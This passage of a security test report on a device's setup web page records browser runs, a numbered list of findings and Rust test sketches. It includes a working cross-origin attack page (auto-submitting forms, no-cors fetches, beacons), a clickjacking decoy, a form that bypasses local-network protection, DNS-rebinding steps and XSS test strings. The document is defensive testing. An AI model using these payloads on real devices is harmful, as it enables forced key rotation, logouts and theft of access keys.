  Display: `white-space: pre-wrap`, `user-select: auto`; triple-click selects the whole `--header …` line, double-click selects only `Bearer`; **no copy button, no clipboard API**. Key not in URL/title/`localStorage`/`sessionStorage`/cookies/resource URLs/console. Keyboard: `Enter` arms, `Space` confirms.
  Double-click (`F`-identical, a **finding BC-6**): one `dblclick` on `#keygen` = arm + one `POST /api/key/generate` — the warning is never shown.
  Pending click: while the POST is in flight `#keygen` is `disabled`; exactly one POST per arm/confirm cycle.
  Server error (state dir `chmod 555`): `POST /api/key/generate` → **400** `{"ok":false,"message":"write …/state/config.json.tmp: Permission denied (os error 13)"}` — toast shows the string verbatim **including the absolute server path** (finding BC-7); `#st-key` stays `set`, old key stays rendered, `#conn` stays hidden. Console: one `400` line.
  Classification: from tailnet source (`http://100.64.0.9:8099`, source `100.64.0.7`, fake whois) the page is byte-identical and generate works (200). From "other" (`192.168.77.1`, source `172.16.5.7`): `GET /` → **403** `text/plain; charset=utf-8` `The setup page is reachable from the setup hotspot and from the tailnet only.` rendered as a bare document, `document.scripts.length == 0`, no key anywhere.
  State dir: `config.json` **mode 0600, uid 1000, the only file**, before and after generation (atomic-rename left no `config.json.tmp` — `src/config.rs:42` works); a fresh state dir mints a key **at startup** (`generated a new access key; read it on the setup page`), so `mcp_key` is never `None` once the unit has run.
  Key rotation is immediate: with the current bearer/`?key=` `GET /shot.jpg` → 500 (past the gate; camera absent), previous key after regeneration → **401**. (`?key=` is honoured for `/shot.jpg` only; `/debug.jpg`, `/mcp` need the bearer header — `src/web.rs:61`.)
- **F:** same flow; key `440fdc1e…edf` → `fc1538f8…edd0`; same 200/400 bodies and toasts; console: 3× the `pattern` error + 5× insecure-password warnings (pre-existing — BC-1/BC-14), no page errors; same dblclick arm-and-confirm, same keyboard behavior, same tailnet/other-client rendering.
- Response headers on `GET /`, `GET /api/state`, `POST /api/key/generate`: only `content-type`, `content-length`, `date` (§3.11).

### 3.10 Rename / hostname (extra control; heavy metacharacter/length coverage)

*Run: `run-flow` (C 160 / F 162), cases a–i.*

- **C:** a) valid `browser-host-9`: `POST /api/hostname {"hostname":"browser-host-9"}` → `200 hostname is now browser-host-9; this page is http://browser-host-9.local/`; toast same; h1/title resync immediately; key-section commands update; a focused typed value survived a 3 s poll cycle.
  b) **metacharacter hostnames** (via the fake `hostname` command, i.e. the read path): `<script>window.__pwned=1</script>` → h1 **text** `on <script>window.__pwned=1</script>`, innerHTML escaped (`&lt;script&gt;…`), `window.__pwned` **undefined**, 0 `<script>`/`<img>` nodes; mixed-quote/`<img onerror>` variant identical. **No XSS: every untrusted string goes through text nodes.** Updated within 0.2–2.6 s (next poll).
  c) **long (80 chars):** h1 renders it fully, wraps inside the card, no truncation/warning; input has no `maxlength`; resyncs to server value.
  d) **empty hostname:** h1 `on `, title `tailvision on`, key section emits the degenerate `claude mcp add --transport http  http://.local/mcp` (+ real Bearer key) — no guard (finding BC-10).
  e) `pattern` case: typing `<script>alert(1)</script>` and clicking Rename **submitted** (server → 400) — the `pattern="[A-Za-z0-9-]+"` guard never fired (finding BC-1): the value fails `new RegExp(p,'v')` in *both* browsers and `checkValidity()` returned true; chromium logged 1 SyntaxError during the run, firefox 9.
  f) same value with the pattern removed by JS → `400 {"ok":false,"message":"hostname must be letters, digits and hyphens"}` (69 B), error toast.
  g) empty submit `{"hostname":""}` → 400 same generic message (BC-11); h) 100×`x` → 400 same; i) 63×`a` → **200** (63-char boundary accepted; 64+ rejected — BC-12).
- **F:** a–d, f–i identical to Chromium, including `checkValidity() === true` for the metacharacter value (the guard is equally dead) and the identical escaping; Firefox's console filled with the pattern error (9× that run).

### 3.11 State polling, response headers, error states

*Run: `run-flow` (C 160 / F 162), with `run-key` header notes; all deliberately-injected faults.*

- `GET /api/state` → 200 `application/json`; body fields: `hostname`, `client`, `wifi{…}`, `scan`, `saved`, `net_error`, `provisioning`, `tailscale{…}`, `camera`, `gadget`, **`key`** (present for hotspot clients — #491 F2, §6), `urls`. Cadence 3.02–3.03 s steady (headless timer batching produced occasional 0 s / up-to-8 s gaps — driver artifact, not page behavior).
- **Response headers on `/` and `/api/state`: only `date`, `content-type`, `content-length`. No CSP, no `X-Frame-Options`, no `Referrer-Policy`, no `Cache-Control`** — §6 (#491 F3) for the first three; **BC-8** for `Cache-Control`.
- **Server down** (`pkill -x tailvision`): after 2 lost polls the `#conn` box appears (~5.9–6.1 s): *"No connection to the unit. If you just pressed Join, the hotspot is away for about a minute; reconnect when it is back, this page catches up by itself."* Failing polls: C logs `net::ERR_CONNECTION_REFUSED` (also as console errors); F logs `NS_ERROR_CONNECTION_REFUSED` via `requestfailed` only. Form submit while down → toast `request failed: Failed to fetch` (C) / `request failed: NetworkError when attempting to fetch resource.` (F), error styling. Restart (listening in 0.3 s): `#conn` hides ~2 s later; title/h1/tiles re-render without reload; 0 unhandled `pageerror`s in any phase of either browser.
- **403 (client reclassified to Other)** — forced with `ip route add 10.42.0.1/32 … src 10.42.1.2` **plus a server restart**, because browsers pool keep-alive sockets (the route alone kept the old source; first attempt recorded 200s — methodology note §3.13-6). curl proof: `GET /api/state` and `POST /api/hostname` both → `403 text/plain; charset=utf-8` len 78 `The setup page is reachable from the setup hotspot and from the tailnet only.` (`require_key` gates the whole router, POSTs included, `src/web.rs:38-78`). Page behavior (both browsers): polls 403; `#conn` after ~5.7 s; a hostname POST's non-JSON 403 body → `r.json()` catch → toast **`HTTP 403`** (error styling); `page.goto(/)` renders the 403 text document with no page chrome. C additionally logs `Failed to load resource: 403` per poll; F logs nothing.
- **Bad `/api/state` bodies** (route intercepts): valid JSON with `net_error` set → red `#neterr` box in ~3 s (`Network: hotspot: nmcli con add failed (fake for the test)`), hidden ~2.8 s after unroute. `200 text/html` `not json at all` → parse throws in `refresh` → `#conn` at ~6.1 s, **no console errors**, recovery ~2.8 s. `500 text/plain boom` → `#conn` ~6.0–6.3 s; C logs two `500` console errors, F none; recovery ~2.8 s.
- **Console totals** (run-flow, all phases): C 18 errors — 1 pattern, 4×400, 7×403, 2×500, 4×ERR_CONNECTION_REFUSED (all deliberate) — 0 pageerrors, 4 requestfailed. F 13 — 9 pattern-validation errors, 4 insecure-password warnings — 0 pageerrors, 4 requestfailed.

### 3.12 Cross-cutting hygiene checks (per run/browsers)

| Check | Chromium record | Firefox record |
|---|---|---|
| `autocomplete` on secret fields | `#psk`, `#authkey` = `autocomplete="new-password"` (run-wifi attrs; run-tailscale computed-type `password` + `new-password`); `#ssid_manual` = `off` (run-wifi) | same attributes; Firefox additionally warns `Password fields present on an insecure (http://) page` (informational, BC-14) |
| PSK cleared after a successful join | `#psk` value `""` immediately after the 200 (run-wifi); kept on aborted request | identical (run-wifi) |
| authkey cleared after success, kept on failure | cleared on 200; kept on 400 (run-tailscale) | identical |
| https-only login link | enforced, 7/7 schemes incl. injection attempts (run-tailscale) | enforced, 7/7 |
| secrets in DOM/URL/console | 0 occurrences for all 3 PSKs and the auth key (run-wifi, run-tailscale) | same |
| metacharacter/long SSID rendering | full plain-text round-trip, 0 injected nodes (run-wifi) | same |
| metacharacter hostname rendering | text-node escaped, 0 injected nodes (run-flow) | same |

### 3.13 Where runs disagree

1. **The `pattern` error on Chromium.** run-wifi (Chromium **161.0.8219.4**): console silent, the error described as Firefox-only. run-flow (Chromium **160.0.8195.19**): one SyntaxError logged, `new RegExp('[A-Za-z0-9-]+','v')` throws there too ("Invalid character class"), and `checkValidity()` returned `true` — i.e. run-flow measured the guard **dead in both browsers**, while run-wifi presented it as dead in Firefox with Chromium unaffected. Both agree the guard is dead in Firefox and that the server 400s everything the form should have blocked. (run-tailscale on Chromium 161 and run-key on Chromium 160 saw only Firefox's error in their captures.) Reported as BC-1 with both measurements.
2. **Favicon.** run-wifi (Chromium 161): every load ended in `ERR_NAME_NOT_RESOLVED` for the favicon — unknown paths 307-redirect to `http://<hostname>.local/` (captive-portal fallback, `src/web.rs:529`) and the browser resolves `<hostname>.local` (BC-13). run-flow (both browsers): *"No favicon request was ever made."* Both attributed to the tip page; the difference is browser build/driver navigation pattern. Firefox headless requested no favicon in either run.
3. **Provisioning-note delay.** run-wifi ~17.0–17.2 s after join; run-flow ~25.3 s (and ~23.9–24.1 s in the Cancel phase). Different fixture environments; both are the "no internet" note path — no contradiction claimed, both timings stand.
4. **`origin` on same-origin POSTs.** run-flow recorded `content-type`+`referer` only for Chromium's `/api/go-online` (Firefox additionally `origin`+`accept`); run-key measured `origin` present in **both** browsers on `/api/key/generate` via `request.all_headers()`. Most likely which headers the drivers recorded, not browser behavior.
5. **Console 4xx/5xx logging.** Chromium logs a `Failed to load resource` line for every injected 400/403/500; Firefox logs none of them. Asymmetric noise only; recorded, not a fault (BC-14).
6. **403 methodology.** run-flow first recorded 200s for everything after a source-route change — pooled keep-alive sockets keep the old source; **a server restart is required** for a browser to observe the new 403. run-crossorigin independently confirms pooled-socket caveats don't change its cross-origin results (fresh navigations per attempt).

---

## 4. Cross-origin: what a page on another local port can fire (run-crossorigin)

*Chromium **160.0.8195.19** / Firefox **162.0** (Playwright 1.66.0), tip `b1dd22d`; commands §2.3; 540 POST attempts + iframe/clickjack/read rows, 288 per browser, reconciled across three sources: what Playwright saw, the server-side pcap of veth-d, and the fake-tool argv log + a hash of the state dir. The two LAN attacker origins (`10.42.0.1:8081` same-host-other-port, `10.42.0.3:8000` other-address) gave **identical results in both browsers**.*

Attacker page (`www/attack.html`, driver-controlled via `?e=<endpoint>&t=<technique>&id=<n>`), verbatim except that `www/clickjack.html` and the `lna4` snippet are appended after:

```html
<!doctype html>
<meta charset="utf-8">
<title>xo attacker</title>
<body>
<h1>Totally harmless page</h1>
<div id="out"></div>
<script>
const P = new URLSearchParams(location.search);
const TARGET = P.get('target') || 'http://10.42.0.1:8080';
const e = P.get('e'), t = P.get('t'), id = P.get('id');
const url = `${TARGET}/api/${e}?xo=${encodeURIComponent(id)}`;
const fields = {ssid: `xo-${id}`, psk: 'xo-psk-12345678', hostname: `xo${id.replace(/[^A-Za-z0-9]/g, '')}`, authkey: `tskey-xo-${id}`};
const json = JSON.stringify(fields);
window.__result = {state: 'pending'};
function done(r) { window.__result = Object.assign({state: 'done'}, r); document.getElementById('out').textContent = JSON.stringify(window.__result); }
function hiddenFrame() { const f = document.createElement('iframe'); f.name = 'sink'; f.style.display = 'none'; document.body.append(f); return f; }
function autoForm(enctype, entries) {
  const sink = hiddenFrame();
  const form = document.createElement('form');
  form.method = 'POST'; form.action = url; form.target = 'sink';
  if (enctype) form.enctype = enctype;
  for (const [k, v] of entries) { const i = document.createElement('input'); i.type = 'hidden'; i.name = k; i.value = v; form.append(i); }
  document.body.append(form);
  sink.addEventListener('load', () => {
    let readable; try { readable = sink.contentDocument.body.innerText; } catch (err) { readable = 'blocked: ' + err.name; }
    done({submitted: true, sink_load: true, readable});
  }, {once: true});
  form.submit();
  setTimeout(() => window.__result.state === 'pending' && done({submitted: true, sink_load: false}), 3000);
}
async function doFetch(opts) {
  try { const r = await fetch(url, opts); let body; try { body = await r.text(); } catch (err) { body = 'blocked: ' + err; }
        done({resolved: true, type: r.type, status: r.status, readable: body});
  } catch (err) { done({resolved: false, error: String(err)}); }
}
switch (t) {
  case 'form-urlencoded': autoForm(null, Object.entries(fields)); break;
  case 'form-multipart': autoForm('multipart/form-data', Object.entries(fields)); break;
  case 'form-textplain': autoForm('text/plain', [[json.slice(0, -1) + ',"x":"', '"}']]); break;
  case 'fetch-nocors-text': doFetch({method: 'POST', mode: 'no-cors', body: json}); break;
  case 'fetch-nocors-json': doFetch({method: 'POST', mode: 'no-cors', headers: {'content-type': 'application/json'}, body: json}); break;
  case 'fetch-cors-text': doFetch({method: 'POST', mode: 'cors', headers: {'content-type': 'text/plain'}, body: json}); break;
  case 'fetch-cors-json': doFetch({method: 'POST', mode: 'cors', headers: {'content-type': 'application/json'}, body: json}); break;
  case 'beacon-text': done({queued: navigator.sendBeacon(url, json)}); break;
  case 'beacon-json': { let q; try { q = navigator.sendBeacon(url, new Blob([json], {type: 'application/json'})); } catch (err) { q = 'threw: ' + err; } done({queued: q}); break; }
  case 'iframe': {
    const f = document.createElement('iframe'); f.src = TARGET + '/?xo=' + id; f.width = 800; f.height = 600;
    f.onload = () => { let readable; try { readable = f.contentDocument.title; } catch (err) { readable = 'blocked: ' + err.name; } done({iframe_load: true, readable}); };
    document.body.append(f);
    setTimeout(() => window.__result.state === 'pending' && done({iframe_load: false}), 5000); break;
  }
  case 'state-read': doFetch({method: 'GET', mode: 'cors'}); break;
}
</script>
```

`www/clickjack.html` — the setup page in a near-invisible iframe (`opacity:0.0001`) under a decoy button; the driver clicked the decoy with the real mouse:

```html
<button id="decoy">Claim your prize</button>
<iframe id="victim"></iframe>
<script>
const P = new URLSearchParams(location.search);
document.getElementById('victim').src = (P.get('target') || 'http://10.42.0.1:8080') + '/?xo=' + P.get('id');
</script>
```

Top-level form (the LNA bypass), evaluated in the attacker origin `http://203.0.113.5:8000`:

```js
() => { const f = document.createElement('form'); f.method = 'POST';
  f.action = 'http://10.42.0.1:8080/api/key/generate?xo=lna4-top'; document.body.append(f); f.submit(); }
```

**What each browser sent** (identical in Chromium 160 and Firefox 162). Over plain http **neither browser sends any `Sec-Fetch-*` header** on the POSTs (only `sec-fetch-mode: cors` on Chromium's preflights); both always send `Origin` (the attacker's) and `Referer`. No response was ever readable cross-origin; the rows describe what the *server executed*:

| Technique | Request the server got | Readable response? |
|---|---|---|
| form-urlencoded | POST, `application/x-www-form-urlencoded`, Origin = attacker | No (cross-origin sink) |
| form-multipart | POST, `multipart/form-data; boundary=…` | No |
| form-textplain | POST, `text/plain`, body `{"ssid":…,"x":"="}\r\n` | No |
| fetch no-cors text/plain | POST, `text/plain;charset=UTF-8` | No (opaque) |
| fetch no-cors with `application/json` header | POST, **`text/plain;charset=UTF-8`** (browser drops the forbidden header) | No |
| fetch cors text/plain | POST, `text/plain` (simple — no preflight) | No (CORS error) |
| fetch cors `application/json` | **OPTIONS only** (ACR-Method POST); server **405**, `allow: POST`, no CORS headers; POST never sent | No |
| sendBeacon string | POST, `text/plain;charset=UTF-8` (returns true) | No |
| sendBeacon JSON Blob | **OPTIONS only**, 405; POST never sent (returns true anyway) | No |
| iframe of `/` | GET `/` 200, no `X-Frame-Options`/CSP; page loads and renders in both browsers | DOM no; **clicks yes** |
| cors GET `/api/state` | GET 200 with full JSON incl. `key`; browser blocks the read | No |

**Per-endpoint result** (legend: **200✔** = action ran; **415✗** = refused `Expected request with Content-Type: application/json`, no tool ran; **405✗** = preflight refused). All 10 endpoints × both LAN origins × both browsers; all cells agreed across browsers:

| Endpoint | Form ×3 | no-cors fetch ×2 | cors text/plain | JSON fetch (preflight) | Beacon text/JSON | iframe / clickjack | Effect when through |
|---|---|---|---|---|---|---|---|
| `/api/wifi/join` | 415✗ | 415✗ | 415✗ | 405✗ | 415✗/405✗ | framed (not driven) | none |
| `/api/wifi/forget` | 415✗ | 415✗ | 415✗ | 405✗ | 415✗/405✗ | framed (not driven) | none |
| `/api/wifi/rescan` | **200✔** | **200✔** | **200✔** | 405✗ | **200✔**/405✗ | **clickjack 200✔** | `nmcli … --rescan yes` |
| `/api/go-online` | **reached** (400: nothing to go online with) | reached (400) | reached (400) | 405✗ | reached (400)/405✗ | framed | with provisioning present (`prov.py`): **200✔ both browsers** — `nmcli con down id tailvision-hotspot`, `con up id ProvNet`, `tailscale up --reset --ssh --json` |
| `/api/cancel` | **200✔** | **200✔** | **200✔** | 405✗ | **200✔**/405✗ | framed | `provisioning` → null |
| `/api/hostname` | 415✗ | 415✗ | 415✗ | 405✗ | 415✗/405✗ | framed (not driven) | none |
| `/api/tailscale/login` | **200✔** | **200✔** | **200✔** | 405✗ | **200✔**/405✗ | **clickjack 200✔** | `tailscale up --reset --ssh --json` |
| `/api/tailscale/key` | 415✗ | 415✗ | 415✗ | 405✗ | 415✗/405✗ | framed (not driven) | none |
| `/api/tailscale/logout` | **200✔** | **200✔** | **200✔** | 405✗ | **200✔**/405✗ | **clickjack (2 clicks) 200✔** | `tailscale logout` |
| `/api/key/generate` | **200✔** | **200✔** | **200✔** | 405✗ | **200✔**/405✗ | **clickjack (2 clicks) 200✔** | `config.json` `mcp_key` rotated: every MCP agent locked out |

Console: only CORS errors for the cors/preflight attempts (Chromium `blocked by CORS policy…`, Firefox `Cross-Origin Request Blocked…`) and Firefox's `insecure (http://) iframe` password warning; no page errors.

**Local Network Access, from the public-looking origin `203.0.113.5:8000`** (documentation range, only inside the namespace; both browsers treated it as public):

- **Chromium 160:** fetch, beacon and iframe **blocked** — `The request client is not a secure context and the resource is in more-private address space 'local'`; form-targeted-at-frame and plain iframe land on `chrome-error://`, key unchanged. With `--disable-features=LocalNetworkAccessChecks` the same form rotates the key → the block was LNA. From private origins (`10.42.0.3`, `10.42.0.1:8081`) there is no LNA check at all.
- **Firefox 162:** `Local Network Access permission required…`; subresources hang, framed loads time out.
- **Top-level form POST (`target=_self`) bypasses LNA in both browsers:** Chromium 160 **and** Firefox 162 navigated to `/api/key/generate`, got 200 and **rotated the key**. An ordinary internet page can fire every action in the six body-less rows, as long as the victim's browser sits on the hotspot or tailnet.

**DNS rebinding** (emulated with `--host-resolver-rules` / `network.dns.forceResolve`; nothing resolved outside the namespace): a page at `http://rebind.attacker.example:8080` — i.e. the unit's own IP under an attacker hostname — **read `/api/state` including the key** (`client: "hotspot"`) and ran JSON POSTs to `/api/hostname` (200, renamed) and `/api/wifi/forget` (200) **in both browsers**. curl-level proof from `10.42.0.2` with `Host: rebind.attacker.example:8080`: `GET /` and `/api/state` → 200 (state incl. key); `POST /api/hostname` → 200; body-less `POST /api/key/generate` → 200. axum also accepts `application/json; charset=utf-8` and `application/merge-patch+json`, both non-simple types, so no browser risk cross-origin.

**What the #491 guard is expected to stop.** Both candidate commits (`2c351dc`, `03c970c`) refuse `/api/*` POSTs unless the request carries `Content-Type: application/json` or `X-Tailvision: 1` — both non-simple, so a cross-origin page needs a preflight, which already 405s; both also add `X-Frame-Options: DENY`, CSP `frame-ancestors 'none'`, `Referrer-Policy: no-referrer`. So: every **200✔** cell above, the top-level-form LNA bypass, and the iframe/clickjack rows are **expected closed by #491 (XO-1, §6)**; the 415/405 cells are already stopped at the tip. Rebinding: the key read is closed by F2 for hotspot clients; rebound POSTs are closed **only if `2c351dc` lands** (its `Host` allow-list rejects foreign Hosts on `/api/*`) — `03c970c` deliberately keeps no Host allow-list, so under it a rebound page can still send same-origin JSON to every endpoint (**XO-2**).

**Caveat for whoever writes the tests** (run-crossorigin): `tests/http_surface.rs` runs on loopback, which is `Other` and always 403s `/api/*`, so it **cannot** catch XO-1 or XO-2 as written — they need a hotspot-classified harness (netns) or an in-module router test.

---

## 5. Findings

Severity: **med** = fix-worthy defect; **low** = real but minor; **nit/info** = recorded noise/robustness. "Runs" names the items whose runs produced the evidence; none of these was fixed; sketches are sketches — not added to the repository. `tests/setup_page.rs` at the tip is a static-string harness (`PAGE = include_str!(…)`), `tests/http_surface.rs` runs the real binary on loopback with `Server::start`/`request`/`.key()` helpers; sketches follow those styles, and where a static check cannot express the fault, a browser-level assertion is sketched instead.

### BC-1 — hostname `pattern` is an invalid v-flag regexp; the client-side guard is dead (med)

`src/setup.html:53`: `pattern="[A-Za-z0-9-]+"`. HTML compiles `pattern` as `/…/v`, where a bare `-` after a range (`0-9-]`) is invalid. **Firefox** logs `Unable to check <input pattern='[A-Za-z0-9-]+'> because '/[A-Za-z0-9-]+/v' is not a valid regular expression` (run-wifi F1; env-recipe; run-tailscale F6; run-key saw it 3× on a clean load) and **skips constraint validation entirely**. run-flow verified `new RegExp(p,'v')` throws in **both** browsers (Chromium 160 "Invalid character class", Firefox 162 "character class escape cannot be used in class range") and `checkValidity() === true`, so the guard never fires **even in Chromium**; Chromium 161 logged no error (see §3.13-1). `<script>alert(1)</script>` submits (§3.10e); the server 400s it, and rendering is text-node safe — no XSS, but the intended client guard is dead code and the Firefox console fills (1 error per validation context; ×9 in one run-flow run). `[A-Za-z0-9\-]+` and `[A-Za-z0-9]+` compile fine in both browsers; bare-hyphen variants `[-A-Za-z0-9]+`, `[\w-]+`, `[a-zA-Z0-9-]+` all fail. Fix candidate `pattern="[A-Za-z0-9\-]+"`. Not closed by anything unmerged.

Handoff: **tests/setup_page.rs** —

```rust
#[test]
fn hostname_pattern_compiles_under_the_v_flag() {
    let tag = input_tag("hostname-in");
    assert!(
        tag.contains("pattern=\"[A-Za-z0-9\\-]+\""),
        "bare '-' in the v-mode class kills the whole pattern: {tag}"
    );
}
```

(Runtime equivalent, already proven in both browsers: set `input.value='<script>alert(1)</script>'`; today `checkValidity()` is `true`. A jsdom-style `new RegExp(pattern,'v')` compile-check is the runtime variant if a DOM runner is ever added.)

### BC-2 — the PSK (and the auth key) cross `exec` in child argv (med)

The fake-tool argv log captured `nmcli con add … wifi-sec.psk S3cr3t-PSK-value-one` — and the fixed hotspot key `wifi-sec.psk tailvision-setup` — on the command line (`netmgr::connect()`), world-readable via `/proc/<pid>/cmdline` for the call's duration on a machine that runs other local processes. Same family (informational there): `tailscale::up_with_key` passes `--auth-key <key>` (`src/tailscale.rs:116`) — confirmed in the fake's argv log; that is the upstream CLI's interface, recorded as a known exposure. Not closed by anything unmerged (#491's "F2" is the `/api/state` key — §6). **Audit the merged #536 `wpa.rs` path for the same `wpa_passphrase`/argv pattern** (run-wifi's explicit note).

Handoff:

```rust
// tests/http_surface.rs style, with a PATH shim nmcli that dumps "$@"
#[tokio::test]
async fn psk_never_reaches_child_argv() {
    let argv = capture_path_shim(|| netmgr::connect("wlan0", "ssid", "Sup3r-Secret")).await;
    assert!(!argv.contains("Sup3r-Secret"), "PSK on the command line is world-readable via procfs");
}
```

### BC-3 — a failed browser login is reported to the page as success (med)

`tailscale_login` (`src/web.rs:452`): when the spawned `tailscale up --json` child dies quickly, `Login::start` returns `Ok(None)` and the endpoint answers **200** `{"ok":true,"message":"login started; the link appears here in a moment"}` even though the login already failed — the toast says success, and only the next poll's `#ts` box shows `Login failed: Error: Tailscale control plane unreachable (fake tailscale)`. Both browsers (run-tailscale F1).

```rust
// fake "tailscale" on PATH that exits 1 with stderr for `up --reset --ssh --json`
#[tokio::test]
async fn tailscale_login_reports_an_immediate_failure() {
    let r = http(addr, "POST", "/api/tailscale/login", &JSON_HEADERS, "{}").await;
    // today: 200 {"ok":true,"message":"login started; ..."}; wanted once the child
    // has exited non-zero within start()'s wait window:
    assert_eq!(r.status, 400);
    assert!(r.body.contains("Tailscale control plane unreachable"));
}
```

(Alternatively keep 200 but make the message truthful.)

### BC-4 — a stale "Login failed" box survives a successful auth-key join (low)

`Login.last_error` is only cleared by `reset()` (logout) or the next `start()`. Reproduced in both browsers: login fails → set status Running via a successful `POST /api/tailscale/key` → `#ts` renders `Logged in as …` **and** the old `Login failed: …` box together (`render()` pushes `t.login_error` with no coordination with `running`) (run-tailscale F2).

```rust
#[test]
fn login_error_box_is_hidden_when_running() {
    assert!(PAGE.contains("t.login_error && !t.running") || PAGE.contains("!t.running && t.login_error"),
        "the Login failed box renders next to 'Logged in as'");
}
```

### BC-5 — the two-step confirm silently disarms on the 3 s re-render (low)

`render()` rebuilds `#ts`/`#key` on every poll, so an armed confirm button is replaced by a fresh unarmed one within ≤3 s: logout armed at t+0.3 s, silently disarmed at t+3.9 s, **no request sent** (measured in both browsers, run-tailscale F3); run-key measured the same reversion on `#keygen` after 5.6 s. Not a security hole (a POST still needs two clicks on the same element), but "Click again to confirm" can vanish under the user's cursor.

Handoff: a Playwright assertion (this needs a real or emulated timer loop; the jsdom-style test cannot without a DOM runner — run-tailscale): after arming, wait one poll interval and assert the button is *still armed* (or deliberately re-armed); i.e. the confirm step must survive `render()`.

### BC-6 — a double-click defeats the keygen confirm (low)

One `dblclick` on `#keygen` = arm-then-confirm in one gesture → exactly one `POST /api/key/generate` and a rotated key, with the "the old one stops working immediately" warning never shown; the handler only checks `dataset.armed` (`src/setup.html:234-237`). Both browsers (run-key K1).

```rust
#[test]
fn keygen_ignores_the_second_click_of_a_double_click() {
    let at = PAGE.find("$('#keygen').onclick").expect("no keygen handler");
    let body = &PAGE[at..PAGE[at..].find("\n};").unwrap()];
    assert!(body.contains("e.detail"),
        "a double-click arms and confirms in one gesture; the handler must ignore e.detail > 1");
}
```

### BC-7 — raw filesystem errors are echoed to the browser, absolute path included (low)

`key_generate` (`src/web.rs:470`) returns `fail(e)` with the raw `anyhow` chain, so a hotspot client's toast reads verbatim `write /home/orion/…/state/config.json.tmp: Permission denied (os error 13)` (run-key K2; both browsers; induced by `chmod 555` on the state dir). Not in #491's scope.

```rust
// tests/http_surface.rs style: run the binary with a state dir it cannot write
#[tokio::test]
async fn key_generate_errors_name_no_path() {
    // (skip as root: a 0o500 dir is writable for root)
    let dir = read_only_temp_dir();
    let mut srv = Server::start(&["--state-dir", dir.path().to_str().unwrap(), "--no-hotspot", …]);
    let r = request(srv.port(), "POST", "/api/key/generate", &[("content-type","application/json")], "{}").await;
    assert_eq!(r.status, 400);
    assert!(!json_field(&r.body, "message").contains(dir.path().to_str().unwrap()),
        "the toast shows the server's state-dir path to any hotspot client");
}
```

### BC-8 — `/api/state` (the response that carries the access key) has no `Cache-Control` (low)

Only `date`, `content-type`, `content-length` on `/`, `/api/state` and the POSTs — no `Cache-Control`/`Pragma`/`Expires`, so an intermediary or browser cache may store the key-bearing JSON (run-key K4). run-flow's header survey (§3.11) recorded all four missing headers together under the #491-F3 tag; the #491 branches are listed as adding `X-Frame-Options`, CSP `frame-ancestors` and `Referrer-Policy` — **cache control is not among them**, so it stays open under every branch (run-key checked the diffs). Reported; testable today on loopback:

```rust
// tests/http_surface.rs style
#[tokio::test]
async fn api_state_is_not_cacheable() {
    let r = http(addr, "GET", "/api/state", &[], "").await;   // 403 on loopback is fine; the header must still be there
    let cc = r.header("cache-control").unwrap_or("");
    assert!(cc.contains("no-store") || cc.contains("no-cache"), "the key response must not be cacheable: {cc:?}");
}
```

### BC-9 — the key is on screen and on the wire for the whole session, with no masking or copy affordance (low; *page half only*)

Every 3 s `GET /api/state` carries the full 48-hex key and `#key` is re-created from it every poll; there is no "show once", no masking, no reveal toggle and no copy button — selection is by careful triple-click in a `word-break:break-all` `<pre>` (a double-click grabs only `Bearer`) (run-key, browsers identical). **The wire half — `key` present in `/api/state` — is the unmerged #491 F2 change and is not re-reported here (§6).** The page-side half (no masking/copy/one-shot) is addressed by nothing unmerged (run-key K3).

```rust
#[test]
fn key_block_offers_a_copy_affordance() {
    let at = PAGE.find("if (s.key) {").expect("no key branch");
    assert!(PAGE[at..at + 1200].contains("button("), "the key is only selectable by hand; offer a copy button");
}
```

**Risk note for #491** (run-key §7, stated here as the doc writer's explicit call): the map says hotspot clients will get `key: null` plus `key_set` from `/api/state`. The Access-key section renders only from `s.key` — if that lands as described, the page's main flow ("note the access key" from a phone standing on the hotspot) loses the key display entirely while a tailnet client keeps it. F2 should land with a page-side plan, not as a pure API fix.

### BC-10 — empty system hostname renders degenerate (low)

If the hostname ever reads empty: h1 `on `, title `tailvision on`, key section emits `claude mcp add --transport http  http://.local/mcp` (real Bearer key included) — broken copy-paste, no guard (run-flow C2; unreachable via the form, which 400s empty submits). Browser-level sketch: fake the `hostname` tool empty, poll once, assert `#key` does not contain `http://.local` and `#hostname` text is non-empty.

### BC-11 — one generic hostname-rejection message (nit)

Empty, over-long and metacharacter submits all answer `hostname must be letters, digits and hyphens` — misleading for empty, and because of BC-1 the browser's own validation UI never supplements it (run-flow C4). Sketch:

```rust
#[test]
fn empty_hostname_gets_its_own_message() {
    let (ok, msg) = web::hostname_message_for("");   // target the validation/mapping; the HTTP endpoint 403s on loopback
    assert!(!ok && msg.to_lowercase().contains("empty"), "{msg}");
}
```

### BC-12 — no client-side length limit (nit)

No `maxlength` on the hostname input; an 80-char hostname renders in full (wraps in the card); the boundary is server-side only (63 accepted, 64+ rejected) (run-flow C3).

### BC-13 — favicon 307 → DNS failure noise (nit, Chromium-only, disputed)

Unknown paths 307 to `http://<hostname>.local/` (captive-portal fallback, `src/web.rs:529`), so on run-wifi's Chromium every load ended `ERR_NAME_NOT_RESOLVED` for `/favicon.ico` (run-wifi F3, "by design but noisy"); run-flow recorded **no favicon request at all** in either browser (§3.13-2). Optional one-line fix candidate: `<link rel="icon" href="data:,">`.

### BC-14 — inherent console noise on the http page (info, no test)

Firefox warns `Password fields present on an insecure (http://) page` on every load of the page (and `insecure (http://) iframe` when framed); Chromium 161 suggests a hidden username field beside the two password inputs; Chromium logs a console error for every 4xx/5xx the driver injected while Firefox logs none (run-flow C6). All inherent to the intentional http captive-portal design; recorded for completeness.

### XO-1 / XO-2 (cross-origin) — see §4 for the full tables; filed under §6 as #491-dependent.

**Not faults, recorded anyway** (so nobody re-derives them): joining while Tailscale is already Running shows the `stay_online` box with no Go-online/Cancel buttons (run-flow C7 — working as designed); the `No key yet; generate one.` branch is dead because `src/main.rs:854` mints a key on first start (run-key K5); the preflight 405 without CORS headers is the safe answer; neither browser sends `Sec-Fetch-Site` over http, so a guard must not rely on it (both browsers *do* always send `Origin` cross-origin — a viable extra layer); `config.json` stays mode 0600 with atomic rename; key rotation via bearer/`?key=` is immediate (401 with the previous key).

---

## 6. Expected to close with #491 / #536 — named here so they are **not re-reported**

Everything below was **reproduced at tip `b1dd22d` in the browsers** and is the known work of the unmerged plan **#491** (branches `2c351dc`, `62d3f8e`, `03c970c` — none built or run here). Per `pending-fixes-map`, the browser item ran at the tip deliberately.

